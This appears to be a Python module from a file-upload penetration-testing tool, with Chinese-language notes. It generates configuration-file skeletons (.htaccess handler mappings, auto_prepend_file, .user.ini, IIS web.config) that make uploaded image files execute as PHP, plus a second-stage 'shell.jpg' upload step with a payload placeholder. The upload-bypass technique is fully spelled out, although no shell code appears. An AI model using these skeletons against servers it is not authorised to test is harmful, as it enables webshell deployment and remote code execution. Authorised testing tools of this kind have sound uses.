"""E · Configuration-upload skeletons and two-stage upload helpers.

Configuration skeletons contain no concrete payload path: use
``{TARGET_PATH}`` / ``{EXT}`` yourself.  They are stored as text only and are
never written automatically, uploaded, or applied by the tool; only the
explicit export dialog may save a skeleton as text.
"""

from __future__ import annotations

from dataclasses import replace

from ..core.model import StagedFile, UploadPayload, UploadTransform
from ..core.utils import append_notes, replace_extension
from .base import ALL_PARSERS, make_transform

CATEGORY = "config"


def _stage(filename: str, content: str, note: str, risk: str = ""):
    def apply(payload: UploadPayload) -> UploadPayload:
        staged = list(payload.staged_files)
        merged = content
        for index, item in enumerate(staged):
            if item.filename == filename:
                merged = item.content.rstrip("\n") + "\n" + content
                staged[index] = StagedFile(
                    filename=filename,
                    content=merged,
                    content_type=item.content_type,
                )
                break
        else:
            staged.append(StagedFile(filename=filename, content=content))
        notes = append_notes(payload.notes, note)
        if risk:
            notes = append_notes(notes, risk)
        # Show the config skeleton in the content preview when this is the
        # only upload in play.  The request builder avoids duplicating it as
        # a second "payload" part in that case.
        return replace(
            payload,
            staged_files=staged,
            content_template=merged,
            notes=notes,
        )

    return apply


def payload_image_jpg(payload: UploadPayload) -> UploadPayload:
    """Second stage helper: target image upload with a {PAYLOAD} placeholder."""

    return replace(
        payload,
        filename=replace_extension(payload.filename, "jpg"),
        content_template="{PAYLOAD}",
        content_type="image/jpeg",
        notes=append_notes(payload.notes, "第二阶段：上传图片名文件（内容保持 {PAYLOAD} 占位）"),
    )


HTACCESS_ADD_TYPE = "AddType application/x-httpd-php .jpg"
HTACCESS_ADD_HANDLER = "AddHandler application/x-httpd-php .jpg"
HTACCESS_SET_HANDLER = r"""<FilesMatch "\.(jpg|png|gif)$">
  SetHandler application/x-httpd-php
</FilesMatch>"""
HTACCESS_PREPEND = "php_value auto_prepend_file {TARGET_PATH}"
HTACCESS_COMBO = (
    "AddType application/x-httpd-php .jpg\n"
    "php_value auto_prepend_file {TARGET_PATH}"
)
USER_INI = "auto_prepend_file={TARGET_PATH}"
WEB_CONFIG = """<configuration>
  <system.webServer>
    <handlers>
      <add name="jpg-handler" path="*.jpg" verb="*" modules="FastCgiModule" scriptProcessor="{TARGET_PATH}" />
    </handlers>
  </system.webServer>
</configuration>"""
NGINX_LOCATION_PROBE = """# Nginx location/PATH_INFO 探测骨架（仅知识参考；Nginx 不读取上传的 .conf）
location ~ ^/upload/(.+[.](jpg|png|gif))(/.*)?$ {
    # 对比：后缀 PATH_INFO 是否会被交给 PHP-FPM
    try_files $uri =404;
}"""


TRANSFORMS: list[UploadTransform] = [
    make_transform(
        id="config_htaccess_addtype",
        name=".htaccess AddType",
        category=CATEGORY,
        description="生成把 .jpg 追加映射到 PHP 处理器的 .htaccess 骨架（示例行为，不保证生效）。",
        applicable_when=["apache_only", "htaccess_allowed"],
        parser_scope=["apache", "php", "generic"],
        fn=_stage(
            ".htaccess",
            HTACCESS_ADD_TYPE,
            "配置上传阶段：.htaccess AddType 骨架",
            "需 AllowOverride FileInfo/Options 与可写目录；不包含真实载荷路径。",
        ),
        example=HTACCESS_ADD_TYPE,
        risk_note="Apache 是否读取上传目录的 .htaccess 取决于 AllowOverride/AllowOverrideList；不保证生效。",
    ),
    make_transform(
        id="config_htaccess_handler",
        name=".htaccess AddHandler",
        category=CATEGORY,
        description="生成 AddHandler application/x-httpd-php .jpg 配置骨架。",
        applicable_when=["apache_only", "htaccess_allowed"],
        parser_scope=["apache", "php", "generic"],
        fn=_stage(
            ".htaccess",
            HTACCESS_ADD_HANDLER,
            "配置上传阶段：.htaccess AddHandler 骨架",
        ),
        example=HTACCESS_ADD_HANDLER,
        risk_note="AddHandler 的实际映射依赖 mod_mime 与处理器配置；可能影响同目录其他文件。",
    ),
    make_transform(
        id="config_htaccess_sethandler",
        name=".htaccess SetHandler（FilesMatch）",
        category=CATEGORY,
        description="生成 FilesMatch + SetHandler 的多行 .htaccess 骨架。",
        applicable_when=["apache_only", "htaccess_allowed"],
        parser_scope=["apache", "php", "generic"],
        fn=_stage(
            ".htaccess",
            HTACCESS_SET_HANDLER,
            "配置上传阶段：.htaccess SetHandler 骨架",
        ),
        example=HTACCESS_SET_HANDLER,
        risk_note="SetHandler 可能覆盖目录内所有匹配文件的处理器；仅骨架，不提供真实路径。",
    ),
    make_transform(
        id="config_htaccess_prepend",
        name=".htaccess php_value auto_prepend_file",
        category=CATEGORY,
        description="生成 auto_prepend_file 配置骨架，路径保持 {TARGET_PATH} 占位。",
        applicable_when=["apache_only", "htaccess_allowed", "php_fpm_strict"],
        parser_scope=["apache", "php", "generic"],
        fn=_stage(
            ".htaccess",
            HTACCESS_PREPEND,
            "配置上传阶段：.htaccess auto_prepend_file 骨架",
        ),
        example=HTACCESS_PREPEND,
        risk_note="仅 PHP mod_php/部分 FPM 配置允许 php_value；现代环境通常禁用。",
    ),
    make_transform(
        id="config_htaccess_combo",
        name=".htaccess 多行组合",
        category=CATEGORY,
        description="AddType 与 auto_prepend_file 的两行组合骨架，保留 {TARGET_PATH} 占位。",
        applicable_when=["apache_only", "htaccess_allowed", "php_fpm_strict"],
        parser_scope=["apache", "php", "generic"],
        fn=_stage(
            ".htaccess",
            HTACCESS_COMBO,
            "配置上传阶段：.htaccess AddType + auto_prepend_file 组合骨架",
        ),
        example=HTACCESS_COMBO,
        risk_note="多条指令叠加更难验证；应逐条在授权环境核对日志与响应。",
    ),
    make_transform(
        id="config_user_ini_auto_prepend",
        name=".user.ini auto_prepend_file",
        category=CATEGORY,
        description="生成 .user.ini 的 auto_prepend_file 骨架，目标路径保持占位。",
        applicable_when=["php_fpm_strict", "user_ini_allowed"],
        parser_scope=["php_fpm", "php", "generic"],
        fn=_stage(
            ".user.ini",
            USER_INI,
            "配置上传阶段：.user.ini auto_prepend_file 骨架",
        ),
        example=USER_INI,
        risk_note=".user.ini 只在 CGI/FastCGI SAPI 的 user_ini 生效窗口内被读取；不支持时无效。",
    ),
    make_transform(
        id="config_web_config_handlers",
        name="web.config handlers",
        category=CATEGORY,
        description="生成 IIS web.config handlers 配置骨架，scriptProcessor 保持 {TARGET_PATH} 占位。",
        applicable_when=["iis_only", "htaccess_allowed"],
        parser_scope=["iis", "generic"],
        fn=_stage(
            "web.config",
            WEB_CONFIG,
            "配置上传阶段：web.config handlers 骨架",
        ),
        example="<handlers><add ... scriptProcessor=\"{TARGET_PATH}\" /></handlers>",
        risk_note="需要 IIS 允许上传目录中的 web.config 生效；handler 名称/模块名因环境而异。",
    ),
    make_transform(
        id="config_nginx_location_probe",
        name="Nginx location / PATH_INFO 探测骨架",
        category=CATEGORY,
        description="生成 Nginx location 规则文本，用于对照 fastcgi_split_path_info 与 PATH_INFO 差异；不是可上传配置。",
        applicable_when=["nginx_only"],
        parser_scope=["nginx", "generic"],
        fn=_stage(
            "nginx.conf",
            NGINX_LOCATION_PROBE,
            "解析器差异参考：Nginx location/PATH_INFO 探测骨架（不可直接上传生效）",
        ),
        example="location ~ ^/upload/(.+[.](jpg|png|gif))(/.*)?$ { ... }",
        risk_note="Nginx 不会读取上传目录中的 .conf；该骨架仅帮助讨论 location 匹配，不构成绕过。",
    ),
    make_transform(
        id="payload_image_jpg",
        name="第二阶段：上传 shell.jpg（{PAYLOAD}）",
        category=CATEGORY,
        description="把主文件改为图片扩展名并恢复 {PAYLOAD} 内容占位，常接在配置上传骨架之后。",
        applicable_when=["apache_only", "htaccess_allowed", "user_ini_allowed", "iis_only"],
        parser_scope=ALL_PARSERS,
        fn=payload_image_jpg,
        example="filename=shell.jpg, Content-Type=image/jpeg, content={PAYLOAD}",
        risk_note="该步骤只重置文件骨架；与 .htaccess/.user.ini 的先后顺序需人工在授权环境验证。",
    ),
]
